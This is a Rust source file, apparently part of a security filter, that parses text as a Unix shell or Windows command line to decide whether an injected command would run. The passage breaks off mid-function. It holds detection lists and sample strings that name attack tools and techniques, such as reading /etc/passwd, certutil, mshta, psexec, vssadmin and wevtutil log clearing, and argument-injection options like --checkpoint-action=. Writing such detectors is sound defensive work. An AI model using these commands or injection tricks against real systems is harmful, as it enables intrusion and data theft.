//! Reads a text as the shell of Linux and other Unix systems reads a line, and says whether a command in it would run.
//!
//! A rule knows the signs of a command, such as a semicolon with a name behind it. A shell has to understand the rest of the line too: if one
//! quote or bracket does not close, it runs nothing of that line. So the text is read to its end, once for each place where a program
//! may have put it: as a command of its own, as an argument, and inside each kind of quotes.
use super::{
    effort,
    names::{self, Use},
};
use memchr::memmem;
use std::sync::LazyLock;

/// Commands within commands. Nobody who writes a text goes further.
const DEEPEST: usize = 24;
/// In a text up to this length a command within the line counts at once: what the program writes behind the text may complete the line. Random
/// signs, as a program for the protection from robots sends them, have a command in some place, but no shell would take such a line.
const SHORT: usize = 256;
/// The name of a command and its arguments are not longer.
const LONGEST: usize = 256;

/// Folders in which programs are, or in which an attacker can have put one.
const FOLDERS: [&[u8]; 16] = [
    b"bin", b"sbin", b"usr", b"tmp", b"var", b"dev", b"opt", b"etc", b"lib", b"lib64", b"root", b"proc", b"run", b"srv", b"mnt", b"private",
];

/// Why a text is not read to its end.
#[derive(Debug, PartialEq)]
enum Stop {
    /// The shell refuses the line.
    Broken,
    /// It is too deep to tell.
    Unclear,
    /// There is a command within the line, and the text is short.
    Runs,
}

type Read<T> = Result<T, Stop>;

/// What a word comes to once its quotes are gone.
#[derive(Default)]
struct Word {
    text: Vec<u8>,
    /// Where the first { stands that is in no quotes.
    brace: Option<usize>,
    /// Part of it is known only when it runs.
    hidden: bool,
    /// `$0` stands in it, which is the shell itself.
    itself: bool,
    /// Braces make several words of it, as in {cat,/etc/passwd}.
    several: bool,
    /// Something in it was quoted, so it is no word of the language and no assignment.
    quoted: bool,
}

impl Word {
    fn push(&mut self, c: u8) {
        if self.text.len() < LONGEST {
            self.text.push(c);
        }
    }

    fn append(&mut self, signs: &[u8]) {
        self.text.extend_from_slice(&signs[..signs.len().min(LONGEST - self.text.len())]);
    }

    /// `name=value` before a command.
    fn assigned(&self) -> Option<&[u8]> {
        let end = self.text.iter().position(|c| !c.is_ascii_alphanumeric() && *c != b'_')?;
        let is_one = end > 0 && !self.text[0].is_ascii_digit() && matches!(&self.text[end..], [b'=', ..] | [b'+', b'=', ..] | [b'[', ..]);
        (is_one && !self.quoted || is_one && self.text.contains(&b'=')).then(|| &self.text[..end])
    }

    /// Whether it could be part of a sentence.
    fn is_plain(&self) -> bool {
        let end = self.text.iter().rposition(|c| !matches!(c, b',' | b'.' | b'!' | b'?' | b':' | b')')).map_or(0, |n| n + 1);
        !self.hidden
            && self.text[..end].iter().all(|c| c.is_ascii_alphanumeric() || *c >= 0x80 || matches!(c, b'\'' | b'-' | b'_' | b':'))
            && !self.text.starts_with(b"-")
    }
}

/// A block of the language that is open, and the word that has to come next.
#[derive(Clone, Copy, PartialEq)]
enum Block {
    Then,
    Fi,
    Do,
    Done,
    Brace,
}

/// The signs that end a word or mean something in it. All others stand for themselves.
const ENDS: [bool; 256] = {
    let (mut ends, signs, mut at) = ([false; 256], b" \t\r\n;&|()<>'\"\\`$", 0);
    while at < signs.len() {
        ends[signs[at] as usize] = true;
        at += 1;
    }
    ends
};

/// Which names a shell knows.
type Names = fn(&[u8]) -> Option<Use>;

struct Reader<'a> {
    s: &'a [u8],
    /// Where its first sign stands that is no blank.
    first: usize,
    names: Names,
    /// Only what is certainly no part of a sentence or a list counts.
    is_strict: bool,
    /// What would count if it was not strict, and whether a command that does nothing hides it: `: some words`
    maybe: bool,
    padded: bool,
    at: usize,
    depth: usize,
    /// A command that would run, in a line that is not over yet.
    found: bool,
    /// The names that the text itself gives a value.
    assigned: Vec<Vec<u8>>,
    /// There is a function, whose words are $1, $2 and $@.
    has_function: bool,
    /// A bracket was closed that is open around the text.
    closed: bool,
    /// How many signs may be read a second time.
    again: usize,
    /// The next command reads what another one says.
    piped: bool,
    /// What the command that is read prints goes into a file.
    writes: bool,
    /// It is a command whose result becomes a part of the line.
    within: bool,
}

fn first_sign(s: &[u8]) -> usize {
    s.iter().position(|c| !c.is_ascii_whitespace()).unwrap_or(s.len())
}

/// Whether `s` is the name of a file with its folders and nothing else. Only one in a folder of programs is a command, or one that is a script.
fn is_only_file(s: &[u8]) -> bool {
    let s = s.trim_ascii();
    let (folder, name) = s.split_at(s.iter().rposition(|c| *c == b'/').map_or(0, |n| n + 1));
    let is_path = s.starts_with(b"/")
        || [&b"./"[..], b"../", b"~/"].iter().any(|start| s.starts_with(start)) && !is_script(name) && name.contains(&b'.');
    is_path
        && s.iter().all(|c| c.is_ascii_alphanumeric() || b"/._-+,:@%=".contains(c))
        && ![&b"bin/"[..], b"sbin/", b"libexec/"].iter().any(|name| folder.ends_with(name))
}

/// Whether a file is one that a shell or Windows would run, by its name.
fn is_script(name: &[u8]) -> bool {
    let ending = name.iter().rposition(|c| *c == b'.').map_or(&b""[..], |n| &name[n + 1..]);
    ["sh", "bash", "ksh", "zsh", "pl", "py", "rb", "cgi", "bin", "run", "elf", "out", "exe", "com", "bat", "cmd", "ps1", "vbs", "jar"]
        .iter()
        .any(|known| ending.eq_ignore_ascii_case(known.as_bytes()))
}

/// Whether the whole text is what developers do with what they have: `npm ci && npm run build`. Nothing in it is fetched by a name or an address, so there
/// is nothing in it for anybody else. Other options than these may name a program.
fn builds(s: &[u8]) -> bool {
    /// Programs, what they are told to do, and whether a name may follow, as in `npm run build`.
    const STEPS: [(&[&str], &[&str], bool); 9] = [
        (&["npm", "pnpm", "yarn", "bun"], &["run", "test", "start", "build", "dev", "lint"], true),
        (&["npm", "pnpm", "yarn", "bun", "composer", "bundle"], &["install", "ci", "i"], false),
        (&["pip", "pip3"], &["install", "requirements.txt"], false),
        (&["cargo"], &["build", "check", "test", "clippy", "fmt", "doc", "run"], true),
        (&["go"], &["build", "test", "vet", "./..."], false),
        (&["git"], &["pull", "fetch", "status"], true),
        (&["docker-compose", "compose"], &["up", "build", "pull", "restart", "ps", "logs"], true),
        (
            &["mvn", "./mvnw", "gradle", "./gradlew"],
            &["clean", "compile", "test", "package", "verify", "install", "deploy", "build", "assemble", "check"],
            false,
        ),
        (&["make", "./configure"], &[], true),
    ];
    const OPTIONS: [&str; 27] = [
        "--",
        "-d",
        "-j",
        "-r",
        "-U",
        "-B",
        "-v",
        "-V",
        "-q",
        "--build",
        "--prod",
        "--production",
        "--release",
        "--watch",
        "--ci",
        "--force",
        "--frozen-lockfile",
        "--legacy-peer-deps",
        "--no-cache",
        "--no-dev",
        "--no-audit",
        "--optimize-autoloader",
        "--omit=dev",
        "--remove-orphans",
        "--upgrade",
        "--workspace",
        "-DskipTests",
    ];
    let is_option =
        |word: &str| OPTIONS.contains(&word) || word.strip_prefix("-j").is_some_and(|count| count.bytes().all(|c| c.is_ascii_digit()));
    let is_plain = |word: &str| word.bytes().all(|c| c.is_ascii_alphanumeric() || b"_-:".contains(&c));
    let is_step = |step: &str| {
        let mut words = step.split_whitespace().skip_while(|word| matches!(*word, "sudo" | "docker"));
        let Some(program) = words.next() else { return false };
        if program == "cd" {
            // Where somebody else can leave a file there may be another project.
            return words.next().is_some_and(|folder| folder == ".." || folder.split('/').all(|part| !part.is_empty() && is_plain(part)))
                && words.next().is_none();
        }
        let mut words = words.filter(|word| !is_option(word));
        let Some(order) = words.next() else { return STEPS.iter().any(|(programs, ..)| programs.contains(&program)) };
        let words: Vec<&str> = words.collect();
        STEPS.iter().any(|(programs, orders, may_follow)| {
            let is_name = |word: &str| is_plain(word) && !word.starts_with('-');
            let is_order = |word: &str| orders.contains(&word) || orders.is_empty() && is_name(word);
            programs.contains(&program)
                && is_order(order)
                && words.iter().all(|word| if *may_follow { is_name(word) } else { is_order(word) })
        })
    };
    s.len() <= 1024
        && std::str::from_utf8(s).is_ok_and(|text| text.trim().split(['\n', ';']).flat_map(|line| line.split("&&")).all(is_step))
}

/// Whether a shell would run something in `s`.
pub fn runs(s: &[u8]) -> bool {
    runs_somehow(s, false)
}

/// Whether that is so without a doubt: a command whose name is no word of a language, with an argument that is none either. This does not depend on
/// what else stands in the text, so nobody can hide a command between ordinary words.
pub fn surely_runs(s: &[u8]) -> bool {
    brings_option(s, true) || may_be_sure(s) && runs_somehow(s, true)
}

/// Whether a command that can be sure stands where one can begin, or something that a shell has to work out first. Most texts have none, and are not
/// read any further.
fn may_be_sure(s: &[u8]) -> bool {
    let mut at = 0;
    effort::spend(s.len() / 8);
    loop {
        at += s[at..].iter().take_while(|c| matches!(c, b' ' | b'\t' | b'+' | b'"' | b'\'' | b')' | b'{' | b'}' | b'!')).count();
        let word = &s[at..];
        let word = &word[..word.iter().position(|c| !c.is_ascii_alphanumeric() && !b"/._+-:".contains(c)).unwrap_or(word.len())];
        at += word.len();
        let next = s.get(at);
        let short = word.rsplit(|c| *c == b'/').next().unwrap_or(word);
        let is_blank = |c: Option<&u8>| matches!(c, Some(b' ' | b'\t' | b'+'));
        if matches!(next, Some(b'$' | b'\\' | b'\'' | b'"' | b'*' | b'?' | b'[' | b'{')) && !word.is_empty()
            || next == Some(&b'$') && !matches!(s.get(at + 1), None | Some(b' ' | b'&' | b'|' | b';'))
            || word == b":" && is_blank(next)
            || matches!(word, b"fi" | b"done")
            || !short.is_empty() && names::of_unix(short).is_some_and(|kind| kind == Use::Always || is_blank(next))
        {
            return true;
        }
        if matches!(word, b"if" | b"then" | b"do" | b"else" | b"while" | b"until" | b"time") && is_blank(next) {
            continue;
        }
        // The next place is behind a sign that ends a command, and behind a=b.
        let ends = |c| {
            (c == b';') | (c == b'|') | (c == b'&') | (c == b'\n') | (c == b'\r') | (c == b'`') | (c == b'(') | (c == b'\\') | (c == b'=')
        };
        let Some(length) = super::first(&s[at..], ends) else {
            return false;
        };
        at += length + 1;
        if s[at - 1] == b'=' {
            let Some(blank) = s[at..].iter().position(|c| !c.is_ascii_alphanumeric() && !b"/._-".contains(c)) else { return false };
            at += blank;
        } else if s[at - 1] == b'\\' && matches!(s.get(at), Some(b'n' | b'r')) {
            at += 1;
        }
    }
}

/// An option for a program that gets the text as its argument, and with which it runs something or writes a file: --output=/var/www/a.php
fn brings_option(s: &[u8], is_strict: bool) -> bool {
    const RUNNING: [&[u8]; 9] = [
        b"-oproxycommand=",
        b"-opermitlocalcommand=",
        b"--checkpoint-action=",
        b"--upload-pack=",
        b"--receive-pack=",
        b"--use-askpass=",
        b"--to-command=",
        b"--use-compress-program=",
        b"--unzip-command=",
    ];
    const FILES: [&[u8]; 5] = [b"--output=", b"--output-document=", b"--post-file=", b"--body-file=", b"--config="];
    if !s.starts_with(b"-") || s.contains(&b' ') {
        return false;
    }
    let s = s.to_ascii_lowercase();
    RUNNING.iter().any(|option| s.len() > option.len() && s.starts_with(option))
        || !is_strict
            && FILES.iter().any(|option| s.strip_prefix(*option).is_some_and(|file| file.starts_with(b"/") || file.starts_with(b"..")))
}

fn runs_somehow(s: &[u8], is_strict: bool) -> bool {
    if !is_strict && brings_option(s, false) {
        return true;
    }
    if is_only_file(s) || is_told(s) || is_named(s) || builds(s) || is_list(s) || is_field(s) || is_of_page(s) {
        return false;
    }
    let left = with_plain_lines(s);
    let s = left.as_deref().unwrap_or(s);
    // $(id 2>&1) in a form that nobody escaped: the text ends where the next field begins.
    if let Some(cut) = s.trim_ascii_end().strip_suffix(b"2>") {
        let open =
            memmem::rfind(cut, b"$(").map(|at| (at + 2, &b")"[..])).or_else(|| memchr::memrchr(b'`', cut).map(|at| (at + 1, &b"`"[..])));
        if let Some((at, close)) = open
            && in_any_place(&[&s[..at], cut[at..].trim_ascii_end(), close].concat(), names::of_unix, is_strict)
        {
            return true;
        }
    }
    // Some programs make a new line of a return.
    if memchr::memchr_iter(b'\r', s).any(|at| s.get(at + 1).is_some_and(|next| *next != b'\n'))
        && in_any_place(&s.iter().map(|c| if *c == b'\r' { b'\n' } else { *c }).collect::<Vec<_>>(), names::of_unix, is_strict)
    {
        return true;
    }
    // Some programs read \n as a new line first.
    if memmem::find(s, b"\\n").is_some() {
        let mut lines = Vec::with_capacity(s.len());
        let mut rest = s;
        while let Some(at) = memmem::find(rest, b"\\n") {
            lines.extend_from_slice(&rest[..at]);
            lines.push(b'\n');
            rest = &rest[at + 2..];
        }
        lines.extend_from_slice(rest);
        let lines = with_plain_lines(&lines).unwrap_or(lines);
        if in_any_place(&lines, names::of_unix, is_strict) {
            return true;
        }
    }
    // A + that stands for a blank, in a text that was written so twice
    let is_twice = s.contains(&b'+') && !s.contains(&b' ') && s.iter().any(|c| b";|&$`\n".contains(c));
    in_any_place(s, names::of_unix, is_strict)
        || is_twice && in_any_place(&s.iter().map(|c| if *c == b'+' { b' ' } else { *c }).collect::<Vec<_>>(), names::of_unix, is_strict)
}

/// Whether the text is a list of words or prices with a | between them: `sql|python`, `a|w|235`, `Free|$0|$19`. As commands none of them has anything
/// to work on, and what one prints is lost when the last one is no program, or one for which a word is none.
fn is_list(s: &[u8]) -> bool {
    const READING: [&[u8]; 6] = [b"python", b"python3", b"perl", b"ruby", b"node", b"php"];
    if s.len() > 512 || memchr::memchr(b'|', s).is_none() || !s.iter().all(|c| c.is_ascii_alphanumeric() || b"|_:.^=-$, ".contains(c)) {
        return false;
    }
    let words: Vec<&[u8]> = s.strip_suffix(b"|").unwrap_or(s).split(|c| *c == b'|').map(<[u8]>::trim_ascii).collect();
    let is_known = |word: &[u8]| names::of_unix(word).is_some() || names::acts(word);
    // "only words" is an unknown command with a word, and a=b id a known one.
    let is_word = |word: &&[u8]| {
        let first = word.split(|c| *c == b' ').next().unwrap_or(word);
        !word.is_empty()
            && (is_price(word)
                || !word.iter().any(|c| matches!(c, b'$' | b',' | b' '))
                || !word.iter().any(|c| matches!(c, b'$' | b'='))
                    && !is_known(first)
                    && first.iter().all(|c| c.is_ascii_alphanumeric() || *c == b'-'))
    };
    // sn|sh: a shell reads nothing behind a word that is no program. $0 is the shell itself.
    let is_idle = |n: usize| {
        let is_behind = |from: usize| n >= from && !is_known(words[n - 1]);
        !names::acts(words[n]) && !words[n].starts_with(b"$0")
            || words[n].starts_with(b"$") && (n == 0 || is_behind(1))
            || is_behind(2) && n + 1 < words.len() && words[n].ends_with(b"sh")
    };
    let is_code = words.len() > 3 && words.iter().all(|word| word.split(|c| *c == b':').all(|part| part.len() == 2));
    words.iter().all(is_word)
        && (0..words.len()).all(is_idle)
        && words.last().is_some_and(|word| !is_known(word) || READING.contains(word) || is_code && names::is_small(word))
}

/// `$0`, `$1,299.00`, `$100K`. For a shell these are its own name and nothing, with the rest of the number.
fn is_price(word: &[u8]) -> bool {
    word.strip_prefix(b"$").is_some_and(|number| {
        let number = number.strip_suffix(b"K").or(number.strip_suffix(b"M")).or(number.strip_suffix(b"k")).unwrap_or(number);
        number.first().is_some_and(u8::is_ascii_digit) && number.iter().all(|c| c.is_ascii_digit() || matches!(c, b'.' | b','))
    })
}

/// The text with a word that is no command in each line that holds only the name of a small one, or prices. Nothing: there is no such line, or the
/// text has less than four. People write lists in this way, and programs the fields that they ask for; whoever attacks needs one line.
fn with_plain_lines(s: &[u8]) -> Option<Vec<u8>> {
    let is_small = |line: &[u8]| {
        let line = line.trim_ascii();
        names::is_line(line) || line.starts_with(b"$") && line.split(|c| *c == b' ').all(|word| is_price(word) || word == b"-")
    };
    let lines = || s.split(|c| *c == b'\n');
    if memchr::memchr(b'\n', s).is_none() || !lines().any(is_small) || lines().filter(|line| !line.trim_ascii().is_empty()).nth(3).is_none()
    {
        return None;
    }
    Some(lines().map(|line| if is_small(line) { &b"x"[..] } else { line }).collect::<Vec<_>>().join(&b'\n'))
}

/// Whether the text is the name of a field in an address that somebody wrote as for a page: `&amp;id=5`
fn is_of_page(s: &[u8]) -> bool {
    s.strip_prefix(b"amp;").is_some_and(|name| names::is_small(name) || name == b"w")
}

/// Whether the text is a name with two words: `title=your id`. The last one would be a command, which tells nothing that is a secret.
fn is_field(s: &[u8]) -> bool {
    memchr::memchr(b'=', s)
        .is_some_and(|at| at > 0 && s[..at].iter().all(|c| c.is_ascii_alphanumeric() || *c == b'_') && is_remark(&s[at + 1..]))
}

/// Whether the text is one word behind another one, and none that would do or tell something as a command: `v=x env`
pub fn is_remark(s: &[u8]) -> bool {
    let mut words = s.split(|c| *c == b' ');
    let is_word = |word: Option<&[u8]>| word.is_some_and(|word| !word.is_empty() && word.iter().all(u8::is_ascii_alphabetic));
    let is_idle = |word: &[u8]| !names::acts(word) && (names::of_unix(word).is_none() || names::is_small(word));
    is_word(words.next()) && words.next().is_some_and(|word| is_word(Some(word)) && is_idle(word)) && words.next().is_none()
}

/// Whether the text is about a command and no order: "curl is not working", "nmap tutorial for beginners". It has three words and more, nothing else,
/// and one of the first joins the others. A word with a point or a slash in it may be a file or an address, with which a command does something.
fn is_told(s: &[u8]) -> bool {
    /// Words that hold a sentence or a title together.
    const JOINING: [&str; 32] = [
        "is",
        "are",
        "was",
        "were",
        "and",
        "or",
        "vs",
        "versus",
        "not",
        "does",
        "has",
        "will",
        "can",
        "cannot",
        "the",
        "of",
        "with",
        "without",
        "how",
        "why",
        "which",
        "for",
        "tutorial",
        "command",
        "commands",
        "error",
        "release",
        "cheat",
        "example",
        "examples",
        "documentation",
        "alternatives",
    ];
    let words = || s.split(|c| *c == b' ').filter(|word| !word.is_empty());
    let is_word = |word: &[u8]| {
        let word = word.strip_suffix(b"?").or_else(|| word.strip_suffix(b",")).or_else(|| word.strip_suffix(b".")).unwrap_or(word);
        !word.is_empty() && word.iter().all(|c| c.is_ascii_alphanumeric() || *c >= 0x80)
    };
    s.len() < 512
        && words().nth(2).is_some()
        && words().all(is_word)
        && words().skip(1).take(2).any(|word| JOINING.iter().any(|known| word.eq_ignore_ascii_case(known.as_bytes())))
}

/// Whether the text is the name of something or somebody: "su arıtma", "mv arctic sea", "pip williams", "echo & the bunnymen", "b&w". It has nothing but
/// words, and a program whose name stands where a command can begin does nothing with them.
fn is_named(s: &[u8]) -> bool {
    const LONGEST: usize = 200;
    /// With words alone these show no file, fetch nothing and run nothing.
    const QUIET: [&[u8]; 13] = [b"alias", b"ar", b"axel", b"echo", b"lynx", b"mv", b"nano", b"pico", b"pip", b"scp", b"su", b"vi", b"vim"];
    /// Some of them move or unpack what a word names. Behind another command that would be an order.
    const MOVING: [&[u8]; 4] = [b"ar", b"axel", b"mv", b"scp"];
    /// Nor do these, when nothing stands behind them, tell more than names and figures.
    const SMALL: [&[u8]; 11] = [b"ash", b"dash", b"echo", b"free", b"groups", b"history", b"jobs", b"last", b"mount", b"time", b"users"];
    let s = s.trim_ascii();
    if s.len() > LONGEST {
        return false;
    }
    let is_letter = |c: Option<&u8>| c.is_some_and(|c| c.is_ascii_alphanumeric() || *c >= 0x80);
    let is_end = |c: Option<&u8>| c.is_none_or(|c| *c == b' ');
    let is_plain = s.iter().enumerate().all(|(at, c)| {
        let (before, behind) = (at.checked_sub(1).and_then(|at| s.get(at)), s.get(at + 1));
        match c {
            b' ' | b'&' => true,
            b'\'' | b'-' => is_letter(before) && is_letter(behind),
            b'.' => is_letter(before) && is_end(behind) || is_end(before) && behind.is_some_and(u8::is_ascii_digit),
            b',' | b':' => is_letter(before) && is_end(behind),
            b'?' | b'!' => is_letter(before) && behind.is_none(),
            _ => is_letter(Some(c)),
        }
    });
    if !is_plain {
        return false;
    }
    let parts: Vec<&[u8]> = s.split(|c| *c == b'&').collect();
    parts.iter().enumerate().all(|(n, part)| {
        let mut words = part.split(|c| *c == b' ').filter(|word| !word.is_empty());
        let Some(name) = words.next() else { return false };
        let Some(next) = words.next() else {
            // Smith & Wesson, black and white: s&w, b&w
            let is_short = |front: &&[u8]| matches!(front, [c] | [.., b' ', c] if c.is_ascii_alphabetic());
            return names::of_unix(name).is_none()
                || parts.len() > 1 && SMALL.contains(&name)
                || *part == b"w" && n > 0 && is_short(&parts[n - 1]);
        };
        // Nobody is called echo drmmtycjscwjhebv: that is how a program looks for a hole.
        let is_word = |word: &[u8]| word.len() <= 12 && !word.iter().any(u8::is_ascii_digit);
        match names::of_unix(name) {
            None => true,
            // What people ask for more often than a server does.
            _ if name == b"ip" && next == b"address" => true,
            _ if names::is_order(name, next) => false,
            _ if name == b"echo" => is_word(next) && words.all(is_word),
            // Sudo Yusuke
            _ if name == b"sudo" => names::of_unix(next).is_none() && is_word(next),
            Some(Use::Always) => QUIET.contains(&name) && !(parts.len() > 1 && MOVING.contains(&name)),
            _ => false,
        }
    })
}

/// Whether a shell would run something in `s` that stands behind another command, or within one of its arguments.
pub fn runs_behind(s: &[u8]) -> bool {
    if is_only_file(s) || is_named(s) || builds(s) || is_list(s) || is_field(s) || is_of_page(s) {
        return false;
    }
    reads(with_plain_lines(s).as_deref().unwrap_or(s), names::of_unix, false, false)
}

/// Whether `s`, which a program gives to a shell as a whole, begins with a command that it knows.
pub fn is_command_line(s: &[u8]) -> bool {
    let line = s.trim_ascii_start();
    let name = &line
        [..line.iter().position(|c| !c.is_ascii_alphanumeric() && !matches!(c, b'/' | b'.' | b'-' | b'_' | b'+')).unwrap_or(line.len())];
    let ends = line.get(name.len()).is_none_or(|c| matches!(c, b' ' | b'\t' | b'\n' | b';' | b'|' | b'&' | b'>' | b'<' | b'$'));
    let name = name.rsplit(|c| *c == b'/').next().unwrap_or(name);
    if !ends || name.len() < 2 || names::of_unix(name).is_none() {
        return reads(s, names::of_unix, true, false);
    }
    // The rest has to be a line of commands as well.
    let mut r = Reader {
        s: line,
        first: first_sign(line),
        names: names::of_unix,
        is_strict: false,
        at: 0,
        depth: 0,
        found: false,
        maybe: false,
        padded: false,
        assigned: Vec::new(),
        has_function: false,
        closed: true,
        again: 4096 + 4 * s.len(),
        piped: false,
        writes: false,
        within: false,
    };
    !matches!(r.whole(true), Err(Stop::Broken))
}

/// Programs of Windows with what stands behind them when somebody uses them, and one sign for the beginning of a path or a switch.
const ORDERS: [(&str, &[&str]); 30] = [
    ("arp", &["-a"]),
    ("attrib", &["+", "-", "\\"]),
    ("cacls", &["\\"]),
    ("cmd", &["/"]),
    ("copy", &["\\"]),
    ("del", &["/", "\\"]),
    ("dir", &["/", "\\"]),
    ("icacls", &["\\"]),
    ("ipconfig", &["", "/"]),
    ("move", &["\\"]),
    (
        "net",
        &["view", "user", "users", "localgroup", "group", "share", "use", "start", "stop", "accounts", "session", "config", "statistics"],
    ),
    ("netsh", &["advfirewall", "firewall", "interface", "wlan", "winhttp"]),
    ("netstat", &["", "-", "/"]),
    ("ping", &["-", "/"]),
    ("powershell", &["-", "/"]),
    ("query", &["user", "session", "process"]),
    ("rd", &["/"]),
    ("reg", &["query", "add", "delete", "save", "export", "import"]),
    ("rmdir", &["/"]),
    ("rundll32", &["\\", "javascript", "url.dll", "shell32", "user32", "advpack"]),
    ("sc", &["query", "create", "config", "start", "stop", "delete"]),
    ("schtasks", &["/"]),
    ("shutdown", &["/", "-"]),
    ("systeminfo", &["", "/"]),
    ("taskkill", &["/"]),
    ("tasklist", &["", "/"]),
    ("type", &["\\"]),
    ("ver", &[""]),
    ("whoami", &["", "/"]),
    ("wmic", &["process", "os", "product", "service", "useraccount", "/"]),
];

/// Programs that do harm with what stands behind them, and whose names are no words. A sentence about them has other words there.
const TOOLS: [(&str, &[&str]); 24] = [
    ("appcmd", &["list", "add", "set", "/"]),
    ("bcdedit", &["/"]),
    ("bitsadmin", &["/"]),
    ("certreq", &["-", "/"]),
    ("certutil", &["-", "/"]),
    ("cmstp", &["/"]),
    ("cscript", &["/", "."]),
    ("dsquery", &["user", "computer", "group", "server", "ou", "site", "subnet", "*", "-"]),
    ("forfiles", &["/"]),
    ("fsutil", &["file", "fsinfo", "volume", "usn"]),
    ("gpresult", &["/"]),
    ("ldifde", &["-"]),
    ("mshta", &[".", "vbscript", "javascript"]),
    ("msiexec", &["/", "-"]),
    ("nltest", &["/"]),
    ("ntdsutil", &["snapshot", "ac", "activate", "ifm", "\"ac"]),
    ("psexec", &["\\", "-", "/"]),
    ("pwsh", &["-", "/"]),
    ("regsvr32", &["/", "\\", "."]),
    ("vssadmin", &["list", "create", "delete", "resize"]),
    ("wbadmin", &["delete", "start", "get"]),
    ("wevtutil", &["cl", "clear-log", "qe", "query-events", "el", "enum-logs", "gl", "epl", "sl"]),
    ("winrs", &["-", "/"]),
    ("wscript", &["/", "."]),
];

/// What PowerShell does and what it does that with: `Get-Process`
const VERBS: [&str; 34] = [
    "add",
    "clear",
    "compress",
    "convertfrom",
    "convertto",
    "copy",
    "disable",
    "enable",
    "enter",
    "expand",
    "export",
    "foreach",
    "format",
    "get",
    "import",
    "install",
    "invoke",
    "move",
    "new",
    "out",
    "register",
    "remove",
    "rename",
    "resolve",
    "restart",
    "resume",
    "select",
    "set",
    "start",
    "stop",
    "suspend",
    "test",
    "where",
    "write",
];
const NOUNS: [&str; 63] = [
    "acl",
    "adcomputer",
    "addomain",
    "adgroup",
    "aduser",
    "bitstransfer",
    "childitem",
    "ciminstance",
    "cimmethod",
    "clixml",
    "command",
    "computer",
    "computerinfo",
    "content",
    "culture",
    "dnsclientcache",
    "dnsname",
    "eventlog",
    "executionpolicy",
    "expression",
    "history",
    "host",
    "hotfix",
    "item",
    "itemproperty",
    "job",
    "localgroup",
    "localgroupmember",
    "localuser",
    "member",
    "module",
    "mpcomputerstatus",
    "mppreference",
    "netadapter",
    "netfirewallrule",
    "netipaddress",
    "netipconfiguration",
    "nettcpconnection",
    "netneighbor",
    "netroute",
    "null",
    "object",
    "process",
    "psdrive",
    "pssession",
    "psreadlineoption",
    "restmethod",
    "scheduledtask",
    "securestring",
    "service",
    "sleep",
    "smbshare",
    "string",
    "tcpconnection",
    "type",
    "variable",
    "volume",
    "webrequest",
    "winevent",
    "wmimethod",
    "wmiobject",
    "wmievent",
    "zipfile",
];

/// The name at the start of a line and what stands behind it, without `^` and `""`, which the command line of Windows drops. The last value says
/// whether there were any within the name.
fn windows_name<'a>(line: &'a [u8], name: &mut Vec<u8>) -> (&'a [u8], bool) {
    name.clear();
    let mut at = 0;
    while at < line.len() && name.len() < 40 {
        match &line[at..] {
            [b'^', ..] => at += 1,
            [b'"', b'"', ..] => at += 2,
            [c, ..] if c.is_ascii_alphanumeric() || matches!(c, b'.' | b'-' | b'_') => {
                name.push(c.to_ascii_lowercase());
                at += 1;
            }
            _ => break,
        }
    }
    let is_split = at > name.len() && name.len() > 2;
    (&line[at..], is_split)
}

/// Whether PowerShell knows this name: `invoke-webrequest`
fn is_cmdlet(name: &[u8]) -> bool {
    let among = |names: &[&str], name: &[u8]| names.iter().any(|known| name == known.as_bytes());
    name.iter().position(|c| *c == b'-').is_some_and(|dash| among(&VERBS, &name[..dash]) && among(&NOUNS, &name[dash + 1..]))
}

/// Whether `s` uses a program of Windows as nobody writes it in a sentence: `& ipconfig /all`, `dir C:\Users`. Without anything behind them
/// they count only behind a sign that begins a command.
pub fn orders_windows(s: &[u8]) -> bool {
    orders_somehow(s, false)
}

/// Whether that is so without a doubt, and not "cmd.exe tutorial for beginners".
pub fn surely_orders_windows(s: &[u8]) -> bool {
    orders_somehow(s, true)
}

/// Whether a name can be one of those that `orders_somehow` knows. Most words are not even as long as one that begins with the same letter.
fn may_order(name: &[u8]) -> bool {
    static LENGTHS: LazyLock<[u64; 256]> = LazyLock::new(|| {
        let mut lengths = [0; 256];
        let listed = ORDERS.iter().map(|(name, _)| name).chain(TOOLS.iter().map(|(name, _)| name)).map(|name| name.as_bytes());
        listed.chain(names::all_of_windows()).chain([&b"start"[..]]).for_each(|name| lengths[usize::from(name[0])] |= 1 << name.len());
        lengths
    });
    name.first().is_some_and(|first| LENGTHS[usize::from(*first)] >> name.len() & 1 == 1) || name.iter().any(|c| matches!(c, b'.' | b'-'))
}

fn orders_somehow(s: &[u8], is_strict: bool) -> bool {
    let mut is_behind = false;
    let mut name = Vec::with_capacity(40);
    let mut left = Some(s);
    let lines = std::iter::from_fn(|| {
        let s = left?;
        let end = super::first(s, |c| (c == b'&') | (c == b'|') | (c == b';') | (c == b'\n') | (c == b'\r'));
        left = end.map(|end| &s[end + 1..]);
        Some(&s[..end.unwrap_or(s.len())])
    });
    let mut lines = lines.enumerate();
    lines.any(|(n, line)| {
        let line = line.trim_ascii();
        let (rest, is_split) = windows_name(line, &mut name);
        is_behind |= n > 0;
        if is_behind && line.get(..9).is_some_and(|name| name.eq_ignore_ascii_case(b"%comspec%")) {
            return true;
        }
        if !may_order(&name) {
            return false;
        }
        let (name, is_file) = name.strip_suffix(b".exe").map_or((&name[..], false), |name| (name, true));
        if name.len() < 2 {
            return false;
        }
        let word = rest.trim_ascii_start();
        let is_apart = word.len() < rest.len() || rest.starts_with(b"/");
        let word = &word[..word.iter().position(|c| matches!(c, b' ' | b'\t')).unwrap_or(word.len())];
        // A short name stands in random signs too, so in a longer text something has to follow it: `&dir c:`
        let is_random = name.len() < 5
            && s.len() > 64
            && !word.first().is_some_and(|c| is_apart && (c.is_ascii_alphanumeric() || b"/-\\%\"'$(.".contains(c)));
        let is_over = !is_random && matches!(rest.first(), None | Some(b' ' | b'\t' | b'"' | b'\'' | b'>' | b'<' | b'(' | b')'));
        let is_known = || {
            names::of_windows(name).is_some() || is_file && [&b"calc"[..], b"notepad", b"mspaint", b"explorer", b"iexplore"].contains(&name)
        };
        // example.com is the name of a site.
        let is_elsewhere = name.ends_with(b".com") || name == b"ftp" || name == b"cipher";
        // wh^oami, and not N^www.example.com^
        if is_split && !is_elsewhere && is_over && is_known() && (is_behind || !word.is_empty() || name.len() > 4) {
            return true;
        }
        let is_told = is_strict && !is_behind && word.first().is_none_or(u8::is_ascii_alphanumeric);
        if is_file && is_over && is_known() && !is_told
            || is_behind
                && is_over
                && !is_elsewhere
                && names::of_windows(name) == Some(Use::Always)
                && !(rest.is_empty() && names::needs_more(name))
        {
            return true;
        }
        if is_cmdlet(name) && is_over {
            // new-item and set-location are names of other things too.
            let is_sure = [
